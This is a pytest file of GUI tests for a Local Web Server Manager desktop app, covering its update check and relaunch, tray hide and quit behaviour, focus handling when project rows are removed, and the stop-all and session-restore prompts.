@pytest.fixture
def release_key(monkeypatch) -> None:
    """A committed key, so `update.offer` can offer anything at all."""
    import base64

    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

    raw = (
        Ed25519PrivateKey.generate()
        .public_key()
        .public_bytes(Encoding.Raw, PublicFormat.Raw)
    )
    monkeypatch.setattr(
        update_key, "RELEASE_PUBLIC_KEY_B64", base64.b64encode(raw).decode()
    )


def _update_window(
    qtbot,
    built,
    *,
    appimage: bool = True,
    check_on_start: bool = True,
    skipped: tuple[int, int, int] | None = None,
    saved: list[str] | None = None,
    window_size: tuple[int, int] | None = None,
    saved_sizes: list[tuple[int, int]] | None = None,
) -> MainWindow:
    controller = build_controller(built, [], FakeProbe())
    updates = (
        mainwindow.UpdateContext(
            appimage="/apps/LocalWebServerManager.AppImage",
            installed=(0, 5, 1),
            check_on_start=check_on_start,
            skipped=skipped,
            save_skip=(saved if saved is not None else []).append,
            window_size=window_size,
            save_window_size=(saved_sizes if saved_sizes is not None else []).append,
        )
        if appimage
        else None
    )
    window = MainWindow(controller, Theme.default(), [], updates=updates)
    qtbot.addWidget(window)
    return window


@pytest.mark.parametrize(
    ("appimage", "check_on_start", "calls"),
    [(False, True, []), (True, False, []), (True, True, [False])],
    ids=["checkout", "appimage-off", "appimage-on"],
)
def test_the_start_up_check_runs_only_for_an_appimage_with_it_on(
    qtbot, built, monkeypatch, appimage, check_on_start, calls
) -> None:
    """LWSM-1548 INV-15: a checkout makes no request at all."""
    seen: list[bool] = []
    monkeypatch.setattr(
        MainWindow, "check_for_updates", lambda self, manual: seen.append(manual)
    )
    window = _update_window(
        qtbot, built, appimage=appimage, check_on_start=check_on_start
    )
    window.show()
    qtbot.waitExposed(window)
    qtbot.wait(50)
    window.hide()
    window.show()
    qtbot.wait(50)

    assert seen == calls
    has_entry = window._check_updates_action is not None
    assert has_entry is appimage


def _drive_check(window: MainWindow, monkeypatch, *, manual, status, body) -> None:
    """Run the real check with the request replaced by an injected reply."""
    from lwsm.update_fetch import Download

    monkeypatch.setattr(Download, "start", lambda self: None)
    window.check_for_updates(manual=manual)
    check = window._update_check
    assert check is not None
    check.download.receive(body)
    check.download.complete(
        error=status != 200, status=status, final_url="https://api.github.invalid"
    )


@pytest.mark.parametrize(
    ("status", "body", "wording"),
    [
        (403, b'{"message": "rate limited"}', "Couldn't reach GitHub"),
        (200, b"<html>", "Couldn't read GitHub's reply."),
        (200, b'{"message": "moved"}', "Couldn't read GitHub's reply."),
        (200, b"[]", "No update is ready to install."),
    ],
    ids=["403", "not-json", "object", "nothing-newer"],
)
def test_a_failed_check_is_silent_at_start_up_and_said_when_asked(
    qtbot, built, monkeypatch, release_key, status, body, wording
) -> None:
    """LWSM-1548 INV-15 and § 4.4."""
    window = _update_window(qtbot, built)

    _drive_check(window, monkeypatch, manual=False, status=status, body=body)
    assert window._update_banner.isHidden()
    assert window._banner.isHidden()

    _drive_check(window, monkeypatch, manual=True, status=status, body=body)
    assert window._update_banner.isHidden()
    assert wording in window._banner_text.text()


@pytest.mark.parametrize("status", [200, 403], ids=["answered", "failed"])
def test_a_finished_update_check_is_let_go(
    qtbot, built, monkeypatch, release_key, status
) -> None:
    """LWSM-1640 (12.6). Each was the window's child, kept until it closed."""
    from lwsm.update_fetch import UpdateCheck

    window = _update_window(qtbot, built)

    _drive_check(window, monkeypatch, manual=False, status=status, body=b"[]")
    QApplication.sendPostedEvents(None, QEvent.Type.DeferredDelete)

    assert window._update_check is None
    assert window.findChildren(UpdateCheck) == []


def _offer(window: MainWindow, version, *, manual: bool = False) -> None:
    window.on_update_releases([_update_release(version)], manual)


def test_an_offer_goes_when_a_later_check_finds_none(qtbot, built, release_key) -> None:
    """LWSM-1672 (16.6). A release can be withdrawn. The strip then said that no
    update was ready beside a notice that offered one."""
    window = _update_window(qtbot, built)
    _offer(window, (0, 6, 0))
    assert not window._update_banner.isHidden(), "precondition"

    window.on_update_releases([], True)

    assert window._banner_text.text() == "No update is ready to install."
    assert window._update_banner.isHidden()


def test_an_offer_shows_the_update_banner_beside_the_message(
    qtbot, built, release_key
) -> None:
    window = _update_window(qtbot, built)
    window.set_status_message("something else")

    _offer(window, (0, 6, 0))

    assert not window._update_banner.isHidden()
    assert "0.6.0" in window._update_banner_text.text()
    assert window._banner_text.text() == "something else"
    assert window._update_banner_open.accessibleName()


def test_skip_persists_and_silences_only_that_version(
    qtbot, built, release_key
) -> None:
    """LWSM-1548 INV-16: stored, so a new window does not offer it again; a
    manual check does; a newer version is offered."""
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))
    window._skip_update((0, 6, 0))
    assert saved == ["0.6.0"]
    assert window._update_banner.isHidden()

    again = _update_window(qtbot, built, skipped=update.parse_version(saved[-1]))
    _offer(again, (0, 6, 0))
    assert again._update_banner.isHidden()

    monkeypatched_open: list[int] = []
    again.open_update_window = lambda: monkeypatched_open.append(1)  # type: ignore[method-assign]
    _offer(again, (0, 6, 0), manual=True)
    assert not again._update_banner.isHidden()
    assert monkeypatched_open == [1]

    newer = _update_window(qtbot, built, skipped=(0, 6, 0))
    _offer(newer, (0, 7, 0))
    assert not newer._update_banner.isHidden()


@pytest.mark.parametrize(
    ("listed", "says_missing"),
    [([(0, 7, 0), (0, 6, 0)], True), ([(0, 7, 0), (0, 5, 1)], False)],
)
def test_the_update_window_names_versions_github_did_not_list(
    qtbot, built, release_key, listed, says_missing
) -> None:
    """LWSM-1553: installed is 0.5.1; a list reaching no lower than 0.6.0 may
    be missing releases, one holding 0.5.1 is not."""
    window = _update_window(qtbot, built)
    window.on_update_releases([_update_release(v) for v in listed], False)
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    text = dialog._notes.document().toPlainText()
    assert ("are not listed here" in text) is says_missing


def test_later_stores_nothing(qtbot, built, release_key) -> None:
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))

    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None and dialog.isVisible()
    dialog._later.click()

    assert saved == []
    assert not window._update_banner.isHidden()


def test_skip_from_the_window_reaches_the_saver(qtbot, built, release_key) -> None:
    saved: list[str] = []
    window = _update_window(qtbot, built, saved=saved)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None

    dialog._skip.click()

    assert saved == ["0.6.0"]
    assert window._update_banner.isHidden()


def test_the_update_window_opens_at_the_remembered_size(
    qtbot, built, release_key
) -> None:
    """LWSM-1582: the stored size reaches the window."""
    window = _update_window(qtbot, built, check_on_start=False, window_size=(500, 300))
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))

    window.open_update_window()

    dialog = window._update_dialog
    assert dialog is not None
    assert dialog.size() == QSize(500, 300)


def test_a_readable_theme_comes_back_from_the_update_window_alone(
    qtbot, built, release_key
) -> None:
    """LWSM-1630 INV-8: a manual check answered after the window went to the
    tray opens the Update window with nothing else on screen."""
    for leftover in QApplication.topLevelWidgets():
        leftover.hide()
    window = _update_window(qtbot, built, check_on_start=False)
    window.set_theme("graphite")
    window.show()
    window.set_hides_to_tray(True)
    window.close()
    _offer(window, (0, 6, 0), manual=True)
    dialog = window._update_dialog
    assert dialog is not None and dialog.isVisible() and not window.isVisible()
    with qtbot.waitActive(dialog):
        dialog.activateWindow()

    qtbot.keyClick(
        dialog,
        Qt.Key.Key_T,
        Qt.KeyboardModifier.ControlModifier | Qt.KeyboardModifier.ShiftModifier,
    )

    assert window.theme_id() == DEFAULT_THEME


def test_a_resized_update_window_is_remembered(qtbot, built, release_key) -> None:
    """LWSM-1582: the size the user gives it is saved on Later, and the next
    window this session opens, for a newer offer, opens at it."""
    sizes: list[tuple[int, int]] = []
    window = _update_window(qtbot, built, check_on_start=False, saved_sizes=sizes)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    dialog.resize(520, 310)

    dialog._later.click()

    assert sizes == [(520, 310)]
    _offer(window, (0, 7, 0))
    window.open_update_window()
    assert window._update_dialog is not dialog
    assert window._update_dialog.size() == QSize(520, 310)


def test_closing_the_app_saves_an_open_update_window_size(
    qtbot, built, release_key
) -> None:
    """Update now ends by closing the main window with the Update window still
    open, so the size must be saved on that path too (LWSM-1582)."""
    sizes: list[tuple[int, int]] = []
    window = _update_window(qtbot, built, check_on_start=False, saved_sizes=sizes)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None
    dialog.resize(530, 320)

    window.close()

    assert sizes == [(530, 320)]


class Waiter:
    """Stands in for the relaunch `update.relaunch` starts: a real pipe, on which
    a test says the waiter runs, or that it ended without a word."""

    def __init__(self) -> None:
        self.targets: list[Path] = []
        heard, self._said = os.pipe()
        self.terminated = False
        self.relaunch = update.Relaunch(
            heard,
            self,  # type: ignore[arg-type]
            outlives_app=True,
        )

    def start(self, target: Path) -> update.Relaunch:
        self.targets.append(target)
        return self.relaunch

    def runs(self) -> None:
        os.write(self._said, b"ready\n")

    def ends(self) -> None:
        if self._said >= 0:
            os.close(self._said)
            self._said = -1

    def terminate(self) -> None:
        self.terminated = True

    def listened_to(self) -> bool:
        """Whether the window still holds its end open."""
        try:
            os.fstat(self.relaunch.fileno())
        except OSError:
            return False
        return True


@pytest.fixture
def waiter(monkeypatch) -> Iterator[Waiter]:
    standing_in = Waiter()
    monkeypatch.setattr(update, "relaunch", standing_in.start)
    yield standing_in
    standing_in.ends()


@pytest.fixture
def told(monkeypatch) -> list[str]:
    """What a message box said, none of them shown."""
    from PySide6.QtWidgets import QMessageBox

    texts: list[str] = []

    def capture(box: QMessageBox) -> int:
        texts.append(box.text())
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    return texts


def test_an_installed_update_relaunches_and_closes(
    qtbot, built, release_key, waiter: Waiter, told: list[str]
) -> None:
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None

    dialog.installed.emit(Path("/apps/LocalWebServerManager.AppImage"))
    waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)

    assert waiter.targets == [Path("/apps/LocalWebServerManager.AppImage")]
    assert told == []
    assert not waiter.listened_to()


def test_the_window_works_while_the_relaunch_starts(
    qtbot, built, waiter: Waiter, told: list[str]
) -> None:
    """LWSM-1638. It waited up to ten seconds on its own thread, frozen. Now it
    says what is about to happen, and does not quit before it can."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)

    window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))
    qtbot.wait(50)

    assert window.isVisible(), "it quit with the relaunch still in its own unit"
    assert "about to reopen" in message_of(window)
    waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)
    assert told == []


@pytest.mark.parametrize("how", ["ended", "silent", "in the app's service"])
def test_a_relaunch_that_may_not_come_tells_the_user_to_open_the_app(
    qtbot, built, waiter: Waiter, monkeypatch, caplog, how: str
) -> None:
    """LWSM-1638. The app closes all the same, and may not come back: with
    nothing heard it only wrote that to its log. Nor does it come back where
    systemd ends the waiter with the app, however well it runs (LWSM-1699)."""
    from PySide6.QtWidgets import QMessageBox

    shown: list[tuple[str, bool]] = []

    def capture(box: QMessageBox) -> int:
        shown.append((box.text(), window.isVisible()))
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    if how == "silent":
        monkeypatch.setattr(update, "RELAUNCH_READY_SECONDS", 0.05)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)

    window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))
    if how == "ended":
        waiter.ends()
    elif how == "in the app's service":
        waiter.relaunch.outlives_app = False
        waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)

    assert len(shown) == 1, "nobody was told"
    text, still_open = shown[0]
    assert "Open Local Web Server Manager again" in text
    assert still_open, "the message was raised with the window already gone"
    assert not waiter.listened_to()


@pytest.mark.parametrize("how", ["close", "shutdown"])
def test_closing_while_the_relaunch_starts_ends_the_wait(
    qtbot, built, waiter: Waiter, told: list[str], monkeypatch, how: str
) -> None:
    """Nothing is said, or done, by a window that has gone."""
    monkeypatch.setattr(update, "RELAUNCH_READY_SECONDS", 0.05)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    quits: list[None] = []

    window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))
    getattr(window, how)()
    window.quit_requested.connect(lambda: quits.append(None))
    waiter.ends()
    qtbot.wait(150)

    assert told == []
    assert quits == []
    assert not waiter.listened_to()


def test_a_relaunch_that_cannot_start_says_so_and_still_closes(
    qtbot, built, release_key, monkeypatch
) -> None:
    """The new file is installed, so closing is still right, but the app must
    not simply vanish: the user is told to open it again (LWSM-1603, review
    row 13.2). Told while the window is still there to read it over."""
    from PySide6.QtWidgets import QMessageBox

    def refuse(_target) -> None:
        raise OSError(2, "No such file or directory: '/bin/sh'")

    monkeypatch.setattr(update, "relaunch", refuse)
    told: list[tuple[str, bool]] = []

    def capture(box: QMessageBox) -> int:
        told.append((box.text(), window.isVisible()))
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))

    assert len(told) == 1, "a relaunch that could not start was not reported"
    text, shown = told[0]
    assert "open" in text.lower() and "again" in text.lower(), text
    assert shown, "the message was raised with the window already gone"
    assert not window.isVisible()


def test_an_installed_update_quits_even_with_a_tray(
    qtbot, built, waiter: Waiter
) -> None:
    """Hidden in the tray, this copy would answer the relaunch's single-instance
    check, and the new copy would exit (LWSM-1017). Not visible is not enough:
    a hidden window is not visible either."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.set_hides_to_tray(True)
    window.show()
    qtbot.waitExposed(window)

    with qtbot.waitSignal(window.quit_requested, timeout=1000):
        window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))
        waiter.runs()


class _Editor(QDialog):
    """A window with unsaved changes, whose question is answered by `keep`."""

    keep = True

    def reject(self) -> None:
        if not self.keep:
            super().reject()


def test_quit_leaves_the_app_open_where_the_user_keeps_editing(qtbot, built) -> None:
    """The tray's Quit reaches an app with Preferences open. "Keep editing" was
    asked with the main window already gone, and the app then quit all the same,
    with what the user chose to keep."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.set_hides_to_tray(True)
    window.show()
    qtbot.waitExposed(window)
    quits: list[int] = []
    window.quit_requested.connect(lambda: quits.append(1))
    outer, inner = _Editor(window), _Editor(window)
    outer.keep = False
    for dialog in (outer, inner):
        dialog.open()
        qtbot.waitExposed(dialog)

    window.request_quit()

    assert (window.isVisible(), inner.isVisible(), quits) == (True, True, [])
    window.close()
    assert not window.isVisible()
    assert window._hidden_in_tray, "the quit given up still ended the next close"

    inner.keep = False
    window.request_quit()

    assert (outer.isVisible(), inner.isVisible(), quits) == (False, False, [1])


@pytest.mark.parametrize("heard", ["runs", "ends"])
def test_an_update_does_not_quit_over_what_the_user_keeps_editing(
    qtbot, built, release_key, waiter: Waiter, told: list[str], heard: str
) -> None:
    """The app no longer reopens then, so it takes back that it is about to, and
    does not say that it will close. Nor does it reopen after a later quit, or
    offer the same version again (LWSM-1672)."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    update_window = window._update_dialog
    assert update_window is not None
    dialog = _Editor(window)
    dialog.open()
    qtbot.waitExposed(dialog)

    update_window.installed.emit(Path("/apps/x.AppImage"))
    getattr(waiter, heard)()
    qtbot.waitUntil(lambda: not waiter.listened_to())
    assert waiter.terminated
    assert not update_window.isVisible(), "it still says the app is about to reopen"

    assert window.isVisible() and dialog.isVisible()
    assert told == []
    assert "about to" not in window._banner_text.text()
    assert "next time" in window._banner_text.text()
    _offer(window, (0, 6, 0), manual=True)
    assert window._banner_text.text() == "No update is ready to install."
    assert not update_window.isVisible()
    dialog.keep = False
    dialog.close()


def test_a_relaunch_that_gave_up_while_a_question_was_open_says_so(
    qtbot, built, waiter: Waiter, told: list[str]
) -> None:
    """LWSM-1699. The waiter gives up after a minute. "Discard" answered later
    than that closed the app without a word, and nothing opened it again."""

    class AnsweredLate(QDialog):
        def reject(self) -> None:
            waiter.ends()
            super().reject()

    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    dialog = AnsweredLate(window)
    dialog.open()
    qtbot.waitExposed(dialog)

    window._on_update_installed(Path("/apps/x.AppImage"), (0, 6, 0))
    waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible())

    assert len(told) == 1, "nobody was told"
    assert "Open Local Web Server Manager again" in told[0]
    assert not waiter.listened_to()


@pytest.mark.parametrize("since", [[(0, 7, 0)], []], ids=["newer", "withdrawn"])
def test_a_check_during_the_download_does_not_change_what_was_installed(
    qtbot, built, release_key, waiter: Waiter, since: list[update.Version]
) -> None:
    """LWSM-1699. The version of the last offer was recorded, not the one the
    Update window installed: a newer release was then said not to be there, and
    one withdrawn since was offered again."""
    window = _update_window(qtbot, built, check_on_start=False)
    _offer(window, (0, 6, 0))
    window.open_update_window()
    installing = window._update_dialog
    assert installing is not None
    window.on_update_releases([_update_release(v) for v in since], False)

    installing.installed.emit(Path("/apps/x.AppImage"))

    _offer(window, (0, 6, 0), manual=True)
    assert window._banner_text.text() == "No update is ready to install."
    _offer(window, (0, 7, 0), manual=True)
    assert "0.7.0" in window._update_banner_text.text()
    assert not window._update_banner.isHidden()


# --- LWSM-1017: closing hides to the tray; Quit quits -------------------------


def test_with_a_tray_closing_hides_and_still_remembers_the_geometry(
    qtbot, built
) -> None:
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.set_hides_to_tray(True)
    quits: list[int] = []
    window.quit_requested.connect(lambda: quits.append(1))

    assert not window.close(), "the close was accepted, so the window is gone"

    assert not window.isVisible()
    assert len(stored) == 1, "hiding did not save the geometry"
    assert quits == []

    # Shown again from the tray, its next hide saves again.
    with qtbot.waitExposed(window):
        window.show()
    window.close()
    assert len(stored) == 2, "a window shown again stopped saving its geometry"

    # Quit from the tray: the window is hidden, and what hiding saved stands.
    window.request_quit()
    assert len(stored) == 2, "a quit while hidden saved the geometry again"
    assert quits == [1]


@pytest.mark.parametrize("route", ["icon", "menu"])
def test_a_hide_from_the_tray_is_a_hide_to_the_tray(qtbot, built, route) -> None:
    """The tray's click and its Hide window hid the window directly, so it
    was never marked hidden in the tray: a question from the tray was then
    asked with no window on screen, and Quit saved the geometry of a hidden
    window (LWSM-1595, review rows 15.1 and 15.2). Both now hide as the close
    button does: the geometry saved while the window is still on screen."""
    from PySide6.QtGui import QIcon
    from PySide6.QtWidgets import QSystemTrayIcon

    from lwsm.tray import Tray

    stored: list[tuple[Rect | None, bool, bool]] = []
    visible_when_saved: list[bool] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: (
            stored.append((rect, maximized, known)),
            visible_when_saved.append(window.isVisible()),
        ),
    )
    window.set_hides_to_tray(True)
    tray = Tray(
        window,
        window._controller,
        QIcon(),
        lambda: None,
        window.request_quit,
        window.stop_all,
        window.can_stop_all,
    )

    if route == "icon":
        tray.icon.activated.emit(QSystemTrayIcon.ActivationReason.Trigger)
    else:
        tray.hide_action.trigger()

    assert not window.isVisible()
    assert window._hidden_in_tray, "a tray hide left the window unmarked"
    assert visible_when_saved == [True], "the geometry was not saved on screen"

    window.request_quit()
    assert len(stored) == 1, "Quit saved a hidden window's geometry again"


def test_the_first_hide_ever_says_so_once_and_remembers_it(qtbot, built) -> None:
    saved: list[bool] = []
    window = geometry_window(
        qtbot, built, two_rows(), save_tray_notice_shown=saved.append
    )
    window.set_hides_to_tray(True)
    notices: list[int] = []
    window.first_hidden_to_tray.connect(lambda: notices.append(1))

    window.close()
    with qtbot.waitExposed(window):
        window.show()
    window.close()

    assert notices == [1], "the notice was not shown exactly once"
    assert saved == [True], "that it was shown was not remembered"


def test_a_notice_shown_in_an_earlier_run_is_not_shown_again(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows(), tray_notice_shown=True)
    window.set_hides_to_tray(True)
    notices: list[int] = []
    window.first_hidden_to_tray.connect(lambda: notices.append(1))

    window.close()

    assert notices == []


def test_without_a_tray_closing_closes(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows())
    assert window.close()


def test_file_quit_quits_even_with_a_tray(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows())
    window.set_hides_to_tray(True)
    window.hide()

    with qtbot.waitSignal(window.quit_requested, timeout=1000):
        window._quit_action.trigger()


# --- LWSM-1541: focus when the focused project row leaves the list ------------


def _focused_name(window) -> str:
    focused = window.focusWidget()
    if focused is window._filter:
        return "filter"
    row = next(
        (r for r in rows_of(window) if r is focused or r.isAncestorOf(focused)), None
    )
    return "nothing" if row is None else row._name.text().split(" (")[0]


def _focus_window(qtbot, built, tmp_path, names):
    window, controller = rescan_window(
        qtbot,
        built,
        [record(name, 5001 + n) for n, name in enumerate(names)],
        tmp_path,
        FakeScanResult(),
        saves=[],
    )
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    return window, controller


def _remove_row(window, controller, how: str, name: str) -> None:
    path = Path(f"/srv/{name}")
    if how == "rescan":
        controller.set_records([r for r in controller.records() if r.path != path])
        controller.poll_once()
    else:
        window.set_project_hidden(path, True)


@pytest.mark.parametrize("how", ["rescan", "hide"])
@pytest.mark.parametrize(
    ("gone", "lands"),
    [("a", "b"), ("b", "c"), ("c", "b")],
    ids=["first", "mid", "last"],
)
def test_focus_leaving_a_removed_row_goes_to_the_next_row_else_the_previous(
    qtbot, built, tmp_path, how, gone, lands
) -> None:
    """Measured: Qt picks the next row, but past the last row it wraps to the
    filter box at the top, away from a magnifier's view of the list's end."""
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    row_named(window, gone).setFocus()
    assert _focused_name(window) == gone, "the fixture must focus the row"

    _remove_row(window, controller, how, gone)

    assert _focused_name(window) == lands
    window.shutdown()


@pytest.mark.parametrize("how", ["rescan", "hide"])
def test_focus_on_a_button_inside_the_removed_row_moves_too(
    qtbot, built, tmp_path, how
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    row_named(window, "c").start_button.setFocus()
    assert row_named(window, "c").start_button.hasFocus(), "the fixture"

    _remove_row(window, controller, how, "c")

    assert _focused_name(window) == "b"
    window.shutdown()


@pytest.mark.parametrize("how", ["rescan", "hide"])
def test_focus_leaving_the_only_row_goes_to_the_filter_box(
    qtbot, built, tmp_path, how
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a"])
    row_named(window, "a").setFocus()

    _remove_row(window, controller, how, "a")

    assert _focused_name(window) == "filter"
    window.shutdown()


def test_focus_skips_rows_the_filter_has_hidden(qtbot, built, tmp_path) -> None:
    """The neighbour must be one the user can see."""
    window, controller = _focus_window(qtbot, built, tmp_path, ["api", "app", "zed"])
    window._filter.setText("ap")
    row_named(window, "app").setFocus()
    assert _focused_name(window) == "app", "the fixture must focus the row"

    _remove_row(window, controller, "hide", "app")

    assert _focused_name(window) == "api"
    window.shutdown()


def test_focus_leaving_a_dropped_row_skips_a_row_the_user_hid(
    qtbot, built, tmp_path
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    window.set_project_hidden(Path("/srv/b"), True)
    row_named(window, "c").setFocus()
    assert _focused_name(window) == "c", "the fixture must focus the row"

    _remove_row(window, controller, "rescan", "c")

    assert _focused_name(window) == "a"
    window.shutdown()


def test_a_merge_on_a_window_without_a_projects_file_still_reaches_the_controller(
    qtbot, built
) -> None:
    """12.1 (LWSM-1570): `_apply_merge` returned before `set_records` when there
    was no projects file, the shape `_write_records` was fixed for in
    LWSM-1282. The save needs a file; the in-memory update does not."""
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    assert window._projects_file is None, "precondition"

    window._apply_merge(
        registry.MergeResult([record("a", 5005), record("b", 5006)], [], {}),
        "merged",
        "rescan",
    )

    assert [row.name for row in controller.rows()] == ["a", "b"]
    window.shutdown()


def test_a_second_update_check_replaces_the_first_instead_of_doubling_it(
    qtbot, built, monkeypatch
) -> None:
    """12.4 (LWSM-1570): both checks stayed connected, so one reply was offered
    twice."""
    from lwsm.update_fetch import Download

    window = _update_window(qtbot, built)
    monkeypatch.setattr(Download, "start", lambda self: None)
    window.check_for_updates(manual=True)
    first = window._update_check
    assert first is not None
    offers: list[object] = []
    monkeypatch.setattr(
        window, "on_update_releases", lambda releases, manual: offers.append(releases)
    )
    window.check_for_updates(manual=True)
    second = window._update_check
    assert second is not first

    first.found.emit([])
    second.found.emit([])

    assert len(offers) == 1, "the replaced check still answered"


def test_the_tree_stop_table_clips_a_long_command_like_the_disclosure(
    qtbot, built, monkeypatch
) -> None:
    """19.1: the table showed `member.cmdline` unclipped."""
    from PySide6.QtWidgets import QDialog, QTableWidget

    from lwsm.foreign import Member, Tree
    from lwsm.questiontext import MAX_COMMAND_CHARS, shown_command

    shown: list[QDialog] = []

    def fake_exec(dialog) -> int:
        shown.append(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    long = "node " + "x" * (3 * MAX_COMMAND_CHARS)
    tree = Tree(
        members=(Member(pid=9999, started=0.0, exe="/bin/node", cmdline=long),),
        handles=(),
    )

    window._confirm_tree_dialog(Path("/srv/theirs"), tree, 0)

    table = shown[0].findChild(QTableWidget)
    cell = table.item(0, 3).text()
    assert cell == shown_command(long)
    assert len(cell) <= MAX_COMMAND_CHARS


# --- LWSM-1035: restore last session, and stop all ----------------------------


def _row(name: str) -> types.SimpleNamespace:
    return types.SimpleNamespace(name=name, path=Path(f"/srv/{name}"))


def _hidden_in_the_tray(qtbot, built, **kwargs) -> tuple[MainWindow, list[int]]:
    """A shown window closed into the tray, brought back by a spy that shows it."""
    window = geometry_window(qtbot, built, two_rows(), tray_notice_shown=True, **kwargs)
    window.set_hides_to_tray(True)
    window.close()
    assert not window.isVisible()
    brought: list[int] = []

    def bring_forward() -> None:
        brought.append(1)
        window.show()

    window.set_bring_forward(bring_forward)
    return window, brought


def test_stop_all_asks_once_naming_what_it_stops_and_what_it_leaves(
    qtbot, built, monkeypatch
) -> None:
    asked: list[tuple[list[str], list[str]]] = []
    answer = [False]

    def confirm(names: list[str], left: list[str]) -> bool:
        asked.append((names, left))
        return answer[0]

    window = geometry_window(qtbot, built, two_rows(), confirm_stop_all=confirm)
    controller = window._controller
    stopped: list[list[Path]] = []
    monkeypatch.setattr(
        controller, "stop_all_split", lambda: ([_row("a"), _row("c")], [_row("b")])
    )
    monkeypatch.setattr(
        controller, "stop_all", lambda paths: stopped.append(list(paths))
    )
    controller.projects_changed.emit()

    window.stop_all_button.click()
    assert asked == [(["a", "c"], ["b"])]
    assert stopped == [], "a No still stopped something"

    answer[0] = True
    window.stop_all()
    assert stopped == [[Path("/srv/a"), Path("/srv/c")]]

    monkeypatch.setattr(controller, "stop_all_split", lambda: ([], [_row("b")]))
    window.stop_all()
    assert len(asked) == 2, "Stop all asked with nothing to stop"


def test_the_stop_all_button_is_enabled_only_while_something_would_stop(
    qtbot, built, monkeypatch
) -> None:
    window = geometry_window(qtbot, built, two_rows())
    controller = window._controller
    assert not window.stop_all_button.isEnabled(), "enabled with nothing running"
    assert window.stop_all_button.text() == "Stop &all"

    monkeypatch.setattr(controller, "stop_all_split", lambda: ([_row("a")], []))
    controller.projects_changed.emit()
    assert window.stop_all_button.isEnabled()


def test_the_restore_question_starts_each_on_yes_and_nothing_on_no(
    qtbot, built, monkeypatch
) -> None:
    asked: list[list[str]] = []
    answer = [False]

    def ask(names: list[str], _unsure: bool) -> bool:
        asked.append(names)
        return answer[0]

    window = geometry_window(qtbot, built, two_rows(), ask_restore=ask)
    controller = window._controller
    started: list[Path] = []
    monkeypatch.setattr(controller, "start_project", started.append)
    paths = (Path("/srv/b"), Path("/srv/gone"), Path("/srv/a"))

    controller.restore_offered.emit(paths)
    qtbot.waitUntil(lambda: bool(asked), timeout=1000)
    assert asked == [["b", "a"]], "the question did not name what it starts"
    assert started == []

    answer[0] = True
    controller.restore_offered.emit(paths)
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=1000)
    assert started == [Path("/srv/b"), Path("/srv/a")]


def test_a_quit_during_the_restore_starts_no_more(qtbot, built, monkeypatch) -> None:
    """LWSM-1713. The first project's own question was open when the user chose
    Quit, and the next server was started all the same."""
    window = geometry_window(
        qtbot, built, two_rows(), ask_restore=lambda _names, _unsure: True
    )
    started: list[Path] = []

    def start(path: Path) -> None:
        started.append(path)
        window.request_quit()

    monkeypatch.setattr(window._controller, "start_project", start)

    window._offer_restore((Path("/srv/a"), Path("/srv/b")))

